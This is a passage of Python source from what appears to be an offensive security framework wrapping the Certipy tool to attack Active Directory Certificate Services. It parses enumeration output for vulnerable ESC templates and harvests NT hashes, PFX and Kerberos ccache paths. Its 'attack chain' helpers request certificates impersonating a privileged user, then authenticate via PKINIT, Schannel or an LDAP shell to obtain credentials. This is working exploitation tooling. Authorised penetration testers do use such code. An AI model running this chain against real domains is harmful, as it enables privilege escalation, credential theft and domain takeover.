        # Try to find the outermost JSON object
        brace_start = text.find("{")
        if brace_start == -1:
            return None
        # Find matching closing brace
        depth = 0
        for i, ch in enumerate(text[brace_start:], start=brace_start):
            if ch == "{":
                depth += 1
            elif ch == "}":
                depth -= 1
                if depth == 0:
                    try:
                        return json.loads(text[brace_start : i + 1])
                    except json.JSONDecodeError:
                        return None
        return None

    @staticmethod
    def _extract_cas_from_json(
        data: dict[str, Any],
    ) -> list[CertificateAuthority]:
        """Extract CA information from parsed Certipy JSON."""
        cas: list[CertificateAuthority] = []
        raw_cas = data.get("Certificate Authorities", {})
        if isinstance(raw_cas, dict):
            for _idx, ca_data in raw_cas.items():
                if not isinstance(ca_data, dict):
                    continue
                ca = CertificateAuthority(
                    ca_name=ca_data.get("CA Name", ""),
                    dns_name=ca_data.get("DNS Name", ""),
                    certificate_subject=ca_data.get("Certificate Subject", ""),
                    certificate_serial=ca_data.get("Certificate Serial Number", ""),
                    certificate_validity_start=ca_data.get(
                        "Certificate Validity Start", ""
                    ),
                    certificate_validity_end=ca_data.get(
                        "Certificate Validity End", ""
                    ),
                    web_enrollment=ca_data.get("Web Enrollment", ""),
                    user_specified_san=ca_data.get("User Specified SAN", ""),
                    request_disposition=ca_data.get("Request Disposition", ""),
                    enforce_encryption_for_requests=ca_data.get(
                        "Enforce Encryption for Requests", ""
                    ),
                    permissions=ca_data.get("Permissions", {}),
                    vulnerabilities=ca_data.get("Vulnerabilities", []),
                )
                cas.append(ca)
        return cas

    @staticmethod
    def _extract_templates_from_json(
        data: dict[str, Any],
    ) -> list[CertificateTemplate]:
        """Extract template information from parsed Certipy JSON."""
        templates: list[CertificateTemplate] = []
        raw_templates = data.get("Certificate Templates", {})
        if isinstance(raw_templates, dict):
            for _idx, tpl_data in raw_templates.items():
                if not isinstance(tpl_data, dict):
                    continue
                ekus = tpl_data.get("Extended Key Usage", [])
                if isinstance(ekus, str):
                    ekus = [ekus]
                # Extract minimum key size from various possible field names
                min_key = tpl_data.get(
                    "Minimum RSA Key Length",
                    tpl_data.get(
                        "Minimum Key Size",
                        tpl_data.get("msPKI-Minimal-Key-Size", 2048),
                    ),
                )
                try:
                    min_key = int(min_key)
                except (TypeError, ValueError):
                    min_key = 2048

                # Check auto-enrollment
                auto_enroll = tpl_data.get(
                    "AutoEnrollment",
                    tpl_data.get("Auto Enrollment", False),
                )

                tpl = CertificateTemplate(
                    template_name=tpl_data.get("Template Name", ""),
                    display_name=tpl_data.get("Display Name", ""),
                    enabled=tpl_data.get("Enabled", True),
                    client_authentication=tpl_data.get(
                        "Client Authentication", False
                    ),
                    enrollee_supplies_subject=tpl_data.get(
                        "Enrollee Supplies Subject", False
                    ),
                    any_purpose=tpl_data.get("Any Purpose", False),
                    extended_key_usage=ekus,
                    enrollment_permissions=tpl_data.get(
                        "Enrollment Permissions", {}
                    ),
                    write_permissions=tpl_data.get("Object Control Permissions", {}),
                    enrollment_agent=tpl_data.get(
                        "This certificate can be used as enrollment agent", False
                    ),
                    requires_manager_approval=tpl_data.get(
                        "Requires Manager Approval", False
                    ),
                    authorized_signatures_required=tpl_data.get(
                        "Authorized Signatures Required", 0
                    ),
                    no_security_extension=tpl_data.get(
                        "No Security Extension", False
                    ),
                    schema_version=tpl_data.get("Schema Version", 1),
                    validity_period=tpl_data.get("Validity Period", ""),
                    renewal_period=tpl_data.get("Renewal Period", ""),
                    minimum_key_size=min_key,
                    auto_enrollment=bool(auto_enroll),
                    vulnerabilities=tpl_data.get("Vulnerabilities", []),
                )
                templates.append(tpl)
        return templates

    @staticmethod
    def _extract_cas_from_text(text: str) -> list[CertificateAuthority]:
        """Extract CA information from Certipy text output (fallback).

        Tries the standard regex first, then falls back to alternate
        patterns for newer Certipy output formats.
        """
        cas: list[CertificateAuthority] = []
        # Try primary pattern, fall back to v2 pattern
        matches = list(_RE_CA_LINE.finditer(text))
        if not matches:
            matches = list(_RE_CA_LINE_V2.finditer(text))
        for match in matches:
            ca_name = match.group(1).strip()
            if ca_name:
                ca = CertificateAuthority(ca_name=ca_name)
                # Try to find vulnerabilities near this CA entry
                pos = match.end()
                next_ca = _RE_CA_LINE.search(text, pos)
                if next_ca is None:
                    next_ca = _RE_CA_LINE_V2.search(text, pos)
                section = text[pos : next_ca.start() if next_ca else len(text)]
                for esc_match in _RE_ESC_TAG.finditer(section):
                    vuln_tag = f"ESC{esc_match.group(1)}"
                    if vuln_tag not in ca.vulnerabilities:
                        ca.vulnerabilities.append(vuln_tag)
                cas.append(ca)
        return cas

    @staticmethod
    def _extract_templates_from_text(
        text: str,
    ) -> list[CertificateTemplate]:
        """Extract template information from Certipy text output (fallback).

        Tries the standard regex first, then falls back to alternate
        patterns for newer Certipy output formats.
        """
        templates: list[CertificateTemplate] = []
        # Try primary pattern, fall back to v2 pattern
        matches = list(_RE_TEMPLATE_LINE.finditer(text))
        if not matches:
            matches = list(_RE_TEMPLATE_LINE_V2.finditer(text))
        for match in matches:
            tpl_name = match.group(1).strip()
            if tpl_name:
                tpl = CertificateTemplate(template_name=tpl_name)
                # Try to find vulnerabilities near this template entry
                pos = match.end()
                next_tpl = _RE_TEMPLATE_LINE.search(text, pos)
                if next_tpl is None:
                    next_tpl = _RE_TEMPLATE_LINE_V2.search(text, pos)
                section = text[pos : next_tpl.start() if next_tpl else len(text)]

                # Check for ESC tags
                for esc_match in _RE_ESC_TAG.finditer(section):
                    vuln_tag = f"ESC{esc_match.group(1)}"
                    if vuln_tag not in tpl.vulnerabilities:
                        tpl.vulnerabilities.append(vuln_tag)

                # Check key properties from text
                if re.search(
                    r"Enrollee Supplies Subject\s*:\s*True", section, re.IGNORECASE
                ):
                    tpl.enrollee_supplies_subject = True
                if re.search(
                    r"Client Authentication\s*:\s*True", section, re.IGNORECASE
                ):
                    tpl.client_authentication = True
                if re.search(
                    r"Any Purpose\s*:\s*True", section, re.IGNORECASE
                ):
                    tpl.any_purpose = True

                # Extract minimum key size from text
                key_match = re.search(
                    r"(?:Minimum\s+(?:RSA\s+)?Key\s+(?:Length|Size)|"
                    r"msPKI-Minimal-Key-Size)\s*:\s*(\d+)",
                    section,
                    re.IGNORECASE,
                )
                if key_match:
                    try:
                        tpl.minimum_key_size = int(key_match.group(1))
                    except ValueError:
                        pass

                templates.append(tpl)
        return templates

    # ==================================================================
    # General output parsing
    # ==================================================================

    def parse_output(self, raw_output: str) -> dict[str, Any]:
        """Parse arbitrary Certipy output into a structured dictionary.

        Attempts JSON parsing first, then falls back to regex-based text
        extraction.

        Args:
            raw_output: Raw stdout/stderr from Certipy.

        Returns:
            A dictionary with parsed information.  Keys depend on the
            content detected.
        """
        parsed: dict[str, Any] = {
            "raw": raw_output,
            "errors": [],
            "certificates": [],
            "hashes": [],
        }

        # Collect errors
        for m in _RE_ERROR_MSG.finditer(raw_output):
            parsed["errors"].append(m.group(1).strip())

        # Try JSON
        json_data = self._try_parse_json(raw_output)
        if json_data:
            parsed["json"] = json_data

        # Extract NT hashes (try primary then fallback patterns)
        hash_matches = list(_RE_NT_HASH.finditer(raw_output))
        if not hash_matches:
            hash_matches = list(_RE_NT_HASH_V2.finditer(raw_output))
        for m in hash_matches:
            parsed["hashes"].append({
                "username": m.group(1).strip(),
                "nt_hash": m.group(2).strip(),
            })

        # Extract PFX paths (try primary then fallback patterns)
        pfx_paths: list[str] = []
        for m in _RE_PFX_PATH.finditer(raw_output):
            pfx_paths.append(m.group(1))
        if not pfx_paths:
            for m in _RE_PFX_PATH_V2.finditer(raw_output):
                pfx_paths.append(m.group(1))
        if pfx_paths:
            parsed["pfx_files"] = pfx_paths

        # Extract ccache paths (try primary then fallback patterns)
        ccache_paths: list[str] = []
        for m in _RE_CCACHE_PATH.finditer(raw_output):
            ccache_paths.append(m.group(1))
        if not ccache_paths:
            for m in _RE_CCACHE_PATH_V2.finditer(raw_output):
                ccache_paths.append(m.group(1))
        if ccache_paths:
            parsed["ccache_files"] = ccache_paths

        # Extract certificate thumbprints
        for m in _RE_CERT_HASH.finditer(raw_output):
            parsed["certificates"].append({
                "thumbprint": m.group(1).strip(),
            })

        return parsed

    # ==================================================================
    # Convenience: full attack chain helpers
    # ==================================================================

    async def request_and_authenticate(
        self,
        session: Any,
        *,
        ca: str,
        template: str,
        upn: str,
        scheme: str = "ldaps",
        pkinit_fallback: bool = True,
    ) -> tuple[CertipyReqResult, CertipyAuthResult | None]:
        """Convenience method: request a cert, then authenticate with it.

        This is the core two-step exploitation flow for most ESC variants:
        1. Request a certificate with a privileged SAN.
        2. Use PKINIT to authenticate and obtain an NT hash or TGT.
        3. If PKINIT fails and *pkinit_fallback* is enabled, attempt
           Schannel (LDAP over TLS with client cert) or LDAP shell
           as alternative authentication methods.

        Args:
            session:          Active Winxploit session.
            ca:               Certificate Authority name.
            template:         Certificate template name.
            upn:              Target user's UPN.
            scheme:           LDAP scheme.
            pkinit_fallback:  If ``True``, try Schannel/LDAP shell when
                              PKINIT fails.

        Returns:
            Tuple of (request_result, auth_result_or_None).
        """
        req_result = await self.req(
            session,
            ca=ca,
            template=template,
            upn=upn,
            scheme=scheme,
        )
        if not req_result.success or not req_result.pfx_path:
            return req_result, None

        # Validate the PFX before attempting authentication
        pfx_check = self.validate_pfx(req_result.pfx_path)
        if not pfx_check.valid and pfx_check.expired:
            # Certificate is expired, authentication will fail
            auth_result = CertipyAuthResult(
                raw_output="Certificate validation failed before authentication",
                errors=[f"PFX validation: {'; '.join(pfx_check.errors)}"],
            )
            return req_result, auth_result

        # Attempt standard PKINIT authentication
        auth_result = await self.auth(
            session,
            pfx=req_result.pfx_path,
            domain=self.domain,
            dc_ip=self.target,
        )

        # If PKINIT succeeded or fallback is disabled, return immediately
        if auth_result.success or not pkinit_fallback:
            return req_result, auth_result

        # -- PKINIT fallback: try Schannel authentication --
        auth_result = await self._try_schannel_auth(
            session, req_result.pfx_path, auth_result
        )
        if auth_result.success:
            return req_result, auth_result

        # -- PKINIT fallback: try LDAP shell with certificate --
        auth_result = await self._try_ldap_shell_auth(
            session, req_result.pfx_path, auth_result
        )

        return req_result, auth_result

    async def _try_schannel_auth(
        self,
        session: Any,
        pfx_path: str,
        prev_result: CertipyAuthResult,
    ) -> CertipyAuthResult:
        """Attempt Schannel (LDAP over TLS with client certificate) auth.

        This is a fallback when PKINIT is blocked (e.g., PKINIT not
        supported on the DC or the account).  Schannel uses the
        certificate for TLS client authentication to LDAP.

        Args:
            session:      Active Winxploit session.
            pfx_path:     Path to PFX certificate file.
            prev_result:  Previous auth result to merge errors into.

        Returns:
            Updated :class:`CertipyAuthResult`.
        """
        try:
            # certipy auth -pfx <pfx> -ldap-shell uses Schannel
            schannel_cmd = [
                self.certipy_bin, "auth",
                "-pfx", pfx_path,
                "-dc-ip", self.target,
                "-ldap-shell",
            ]
            if self.debug:
                schannel_cmd.append("-debug")

            cmd_str = self._cmd_to_string(schannel_cmd)
            stdout, stderr, rc = await self._exec(session, cmd_str)
            combined = stdout + "\n" + stderr

            if "schannel" in combined.lower() or "ldap shell" in combined.lower():
                result = CertipyAuthResult(
                    success=True,
                    raw_output=stdout,
                )
                result.errors.extend(prev_result.errors)
                result.errors.append("PKINIT failed; succeeded via Schannel/LDAP shell")

                # Try to extract any hash from Schannel output
                hash_match = _RE_NT_HASH.search(combined)
                if not hash_match:
                    hash_match = _RE_NT_HASH_V2.search(combined)
                if hash_match:
                    result.username = hash_match.group(1).strip()
                    result.nt_hash = hash_match.group(2).strip()

                return result
        except Exception:
            pass

        return prev_result

    async def _try_ldap_shell_auth(
        self,
        session: Any,
        pfx_path: str,
        prev_result: CertipyAuthResult,
    ) -> CertipyAuthResult:
        """Attempt certificate-based LDAP authentication as last resort.

        Uses ``certipy auth`` with ``-ldap-shell`` flag to open an
        interactive LDAP session authenticated via the certificate.

        Args:
            session:      Active Winxploit session.
            pfx_path:     Path to PFX certificate file.
            prev_result:  Previous auth result to merge errors into.

        Returns:
            Updated :class:`CertipyAuthResult`.
        """
        try:
            ldap_cmd = [
                self.certipy_bin, "auth",
                "-pfx", pfx_path,
                "-dc-ip", self.target,
                "-domain", self.domain,
                "-ldap-shell",
            ]
            if self.debug:
                ldap_cmd.append("-debug")

            cmd_str = self._cmd_to_string(ldap_cmd)
            stdout, stderr, rc = await self._exec(session, cmd_str)
            combined = stdout + "\n" + stderr

            success_indicators = [
                "authenticated",
                "ldap shell",
                "bound to",
                "connected",
            ]
            if any(ind in combined.lower() for ind in success_indicators):
                result = CertipyAuthResult(
                    success=True,
                    raw_output=stdout,
                )
                result.errors.extend(prev_result.errors)
                result.errors.append(
                    "PKINIT and Schannel failed; succeeded via LDAP shell"
                )
                return result
        except Exception:
            pass

        # All fallbacks failed
        prev_result.errors.append(
            "All PKINIT fallbacks (Schannel, LDAP shell) also failed"
        )
        return prev_result
